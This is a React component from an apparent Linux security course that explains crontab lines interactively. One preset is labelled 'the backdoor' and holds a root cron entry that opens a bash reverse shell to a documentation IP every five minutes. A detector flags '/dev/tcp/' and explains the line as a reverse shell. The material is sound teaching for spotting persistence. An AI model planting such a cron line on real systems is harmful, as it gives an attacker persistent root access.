'use client'
import { useId, useState } from 'react'
import { Frame, btn } from '@/components/mdx/course/Frame'
import { describe, nextRuns, parse } from '@/lib/course/lighthouse/cron'

const FROM = new Date(2026, 11, 19, 17, 0)
const PRESETS: { line: string; system: boolean; label: string }[] = [
  { line: '*/5 * * * * /home/agent/backup.sh', system: false, label: 'every 5 min' },
  { line: '30 2 * * 1-5 /usr/local/bin/report', system: false, label: 'weekdays 02:30' },
  { line: '0 9 1 * 1 /usr/local/bin/remind', system: false, label: 'the OR trap' },
  { line: '@reboot /home/agent/start.sh', system: false, label: '@reboot' },
  { line: '17 3 * * * root find /tmp -type f -mtime +7 -delete', system: true, label: '/etc/cron.d, legit' },
  { line: "*/5 * * * * root /bin/bash -c 'bash -i >& /dev/tcp/203.0.113.9/4444 0>&1'", system: true, label: '/etc/cron.d, the backdoor' },
]
const FIELDS = ['minute', 'hour', 'day of month', 'month', 'day of week']
const DAY = ['Sun', 'Mon', 'Tue', 'Wed', 'Thu', 'Fri', 'Sat']
const MON = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec']
const p2 = (n: number) => String(n).padStart(2, '0')
const fmt = (d: Date) => `${DAY[d.getDay()]} ${d.getDate()} ${MON[d.getMonth()]} ${p2(d.getHours())}:${p2(d.getMinutes())}`

/** Port of Linux deck slide 60: read a crontab line. */
export function CronExplainer({ fig }: { fig?: string }) {
  const [line, setLine] = useState(PRESETS[0].line)
  const [system, setSystem] = useState(false)
  const id = useId()
  const p = parse(line, system)
  const words = line.trim().split(/\s+/)
  return (
    <Frame
      fig={fig}
      label="Interactive: reading a crontab line"
      caption={<>Five time fields, then (in <code>/etc/crontab</code> and <code>/etc/cron.d</code>) the user, then the command. Next runs counted from Saturday 19 December 2026, 17:00. Addresses are documentation examples.</>}
      onReset={() => { setLine(PRESETS[0].line); setSystem(false) }}
      toolbar={<>{PRESETS.map((x) => <button key={x.label} type="button" className={btn(x.line === line)} onClick={() => { setLine(x.line); setSystem(x.system) }}><span className="normal-case tracking-normal">{x.label}</span></button>)}</>}
    >
      <label htmlFor={id} className="mb-1 block font-mono text-[0.64rem] uppercase tracking-[0.14em] text-dim">crontab line</label>
      <input id={id} value={line} onChange={(e) => setLine(e.target.value)} spellCheck={false} autoCapitalize="off"
        className="w-full rounded-md bg-[#060607] px-3 py-2 font-mono text-[0.8rem] text-[#f7f2ee] outline-none focus-visible:ring-2 focus-visible:ring-[var(--accent)]" />
      <label className="mt-2 flex items-start gap-2 text-[0.84rem] text-paper/85">
        <input type="checkbox" checked={system} onChange={(e) => setSystem(e.target.checked)} className="mt-1 accent-[var(--accent)]" />
        <span>system file (<code>/etc/crontab</code>, <code>/etc/cron.d/*</code>): the sixth field is the user</span>
      </label>
      <div className="mt-4" aria-live="polite">
        {!p.ok ? <p className="text-[0.88rem] text-signal">{p.error}</p> : (
          <>
            {!p.special && (
              <ol className="mb-3 flex flex-wrap gap-1.5">
                {FIELDS.map((f, i) => (
                  <li key={f} className="rounded-md border border-line-2 px-2 py-1 text-center">
                    <div className="font-mono text-[0.85rem] text-paper">{words[i]}</div>
                    <div className="font-mono text-[0.6rem] uppercase tracking-[0.08em] text-dim">{f}</div>
                  </li>
                ))}
                {p.user && <li className="rounded-md border border-[var(--accent)]/50 px-2 py-1 text-center"><div className="font-mono text-[0.85rem] text-[var(--accent)]">{p.user}</div><div className="font-mono text-[0.6rem] uppercase tracking-[0.08em] text-dim">runs as</div></li>}
              </ol>
            )}
            <p className="text-[0.95rem] text-paper">{describe(p)}</p>
            <p className="mt-1 break-all font-mono text-[0.76rem] text-mute">runs: {p.command || <em>(no command)</em>}</p>
            {nextRuns(p, FROM).length > 0 && <p className="mt-2 text-[0.84rem] text-paper/85"><span className="font-mono text-[0.64rem] uppercase tracking-[0.12em] text-dim">next · </span>{nextRuns(p, FROM).map(fmt).join(' · ')}</p>}
            {/\/dev\/tcp\//.test(p.command) && <p className="mt-2 border-l-2 border-signal/60 pl-3 text-[0.84rem] text-paper/85">A reverse shell: every 5 minutes, as {p.user ?? 'this user'}, bash opens a TCP connection to the attacker and hands them an interactive shell. Part 08 hunts it.</p>}
          </>
        )}
      </div>
    </Frame>
  )
}
